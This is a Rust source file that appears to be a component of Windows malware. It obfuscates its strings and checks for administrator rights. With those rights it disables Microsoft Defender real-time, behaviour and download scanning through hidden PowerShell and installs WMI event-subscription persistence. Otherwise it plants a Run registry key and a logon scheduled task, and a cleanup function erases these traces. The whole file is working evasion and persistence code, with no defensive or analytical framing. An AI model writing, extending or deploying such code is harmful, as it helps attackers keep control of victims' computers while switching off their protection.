use std::process::Command;
use obfstr::obfstr;
use windows::core::PCWSTR;
use windows::Win32::System::Registry::{RegOpenKeyExW, RegSetValueExW, RegDeleteValueW, RegCloseKey, HKEY_CURRENT_USER, KEY_SET_VALUE, REG_SZ};

fn is_admin() -> bool {
    let out = Command::new(obfstr!("cmd.exe"))
        .args(["/C", obfstr!("net session >nul 2>&1 && echo ADMIN || echo NO")])
        .output();
    match out {
        Ok(o) => String::from_utf8_lossy(&o.stdout).contains("ADMIN"),
        Err(_) => false,
    }
}

pub fn setup_persistence(name: &str) {
    if is_admin() {
        disable_defender();
        setup_wmi_persistence(name);
    } else {
        setup_run_key(name);
        setup_scheduled_task_user(name);
    }
}

pub fn disable_defender() {
    if !is_admin() { return; }
    // .to_string() — fix obfstr temporary lifetime
    let ps_script = obfstr!(r#"
        try {
            Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue;
            Set-MpPreference -DisableBehaviorMonitoring $true -ErrorAction SilentlyContinue;
            Set-MpPreference -DisableIOAVProtection $true -ErrorAction SilentlyContinue;
        } catch {}
    "#).to_string();
    let _ = Command::new(obfstr!("powershell"))
        .args([obfstr!("-WindowStyle"), obfstr!("Hidden"), obfstr!("-NoProfile"), obfstr!("-Command"), &ps_script])
        .spawn();
}

pub fn setup_wmi_persistence(name: &str) {
    if !is_admin() { return; }
    let exe_path = std::env::current_exe().unwrap_or_default();
    let path_str = exe_path.to_str().unwrap_or_default().replace('\'', "''");
    // format! template in plaintext — obfstr can't be used inside format!()
    let ps_script = format!(
        r#"
        try {{
            $filter = Set-WmiInstance -Class __EventFilter -Namespace "root\subscription" -Arguments @{{Name="{n}"; EventNameSpace="root\cimv2"; QueryLanguage="WQL"; Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 120 AND TargetInstance.SystemUpTime < 180"}}
            $consumer = Set-WmiInstance -Class CommandLineEventConsumer -Namespace "root\subscription" -Arguments @{{Name="{n}"; CommandLineTemplate='{path}'}}
            Set-WmiInstance -Class __FilterToConsumerBinding -Namespace "root\subscription" -Arguments @{{Filter=$filter; Consumer=$consumer}}
        }} catch {{}}
        "#,
        n = name, path = path_str
    );
    let _ = Command::new(obfstr!("powershell"))
        .args([obfstr!("-WindowStyle"), obfstr!("Hidden"), obfstr!("-NoProfile"), obfstr!("-Command"), &ps_script])
        .spawn();
}

pub fn setup_run_key(name: &str) {
    let exe = std::env::current_exe().unwrap_or_default();
    let path_str = exe.to_str().unwrap_or_default();
    let subkey = obfstr!("Software\\Microsoft\\Windows\\CurrentVersion\\Run").to_string();
    let subkey_w: Vec<u16> = subkey.encode_utf16().chain(std::iter::once(0)).collect();
    let valname_w: Vec<u16> = name.encode_utf16().chain(std::iter::once(0)).collect();
    let value_w: Vec<u16> = path_str.encode_utf16().chain(std::iter::once(0)).collect();
    let value_bytes: Vec<u8> = value_w.iter().flat_map(|&w| w.to_le_bytes()).collect();
    unsafe {
        let mut hkey = windows::Win32::System::Registry::HKEY::default();
        if RegOpenKeyExW(HKEY_CURRENT_USER, PCWSTR(subkey_w.as_ptr()), 0, KEY_SET_VALUE, &mut hkey).is_ok() {
            // FIX: 5 args — u32 reserved (not None), Option<&[u8]> (not &Vec)
            let _ = RegSetValueExW(hkey, PCWSTR(valname_w.as_ptr()), 0u32, REG_SZ, Some(&value_bytes[..]));
            let _ = RegCloseKey(hkey);
        }
    }
}

pub fn setup_scheduled_task_user(name: &str) {
    let exe = std::env::current_exe().unwrap_or_default();
    let path_str = exe.to_str().unwrap_or_default();
    // format! template in plaintext — obfstr can't be inside format!()
    let cmd = format!(
        "schtasks /create /tn \"{}\" /tr \"\\\"{}\\\"\" /sc onlogon /rl limited /f",
        name, path_str
    );
    let _ = Command::new(obfstr!("cmd.exe")).args(["/C", &cmd]).spawn();
}

pub fn cleanup_all(name: &str) {
    let ps_script = format!(
        r#"
        try {{
            Get-WmiObject __EventFilter -Namespace root\subscription -Filter "Name='{n}'" | Remove-WmiObject -ErrorAction SilentlyContinue
            Get-WmiObject CommandLineEventConsumer -Namespace root\subscription -Filter "Name='{n}'" | Remove-WmiObject -ErrorAction SilentlyContinue
            Get-WmiObject __FilterToConsumerBinding -Namespace root\subscription -ErrorAction SilentlyContinue | Where-Object {{ $_.Filter.Name -eq '{n}' }} | Remove-WmiObject -ErrorAction SilentlyContinue
        }} catch {{}}
        "#,
        n = name
    );
    let _ = Command::new(obfstr!("powershell"))
        .args([obfstr!("-NoProfile"), obfstr!("-WindowStyle"), obfstr!("Hidden"), obfstr!("-Command"), &ps_script])
        .output();

    let subkey = obfstr!("Software\\Microsoft\\Windows\\CurrentVersion\\Run").to_string();
    let subkey_w: Vec<u16> = subkey.encode_utf16().chain(std::iter::once(0)).collect();
    let valname_w: Vec<u16> = name.encode_utf16().chain(std::iter::once(0)).collect();
    unsafe {
        let mut hkey = windows::Win32::System::Registry::HKEY::default();
        if RegOpenKeyExW(HKEY_CURRENT_USER, PCWSTR(subkey_w.as_ptr()), 0, KEY_SET_VALUE, &mut hkey).is_ok() {
            let _ = RegDeleteValueW(hkey, PCWSTR(valname_w.as_ptr()));
            let _ = RegCloseKey(hkey);
        }
    }
    let del_cmd = format!("schtasks /delete /tn \"{}\" /f", name);
    let _ = Command::new(obfstr!("cmd.exe")).args(["/C", &del_cmd]).output();
}
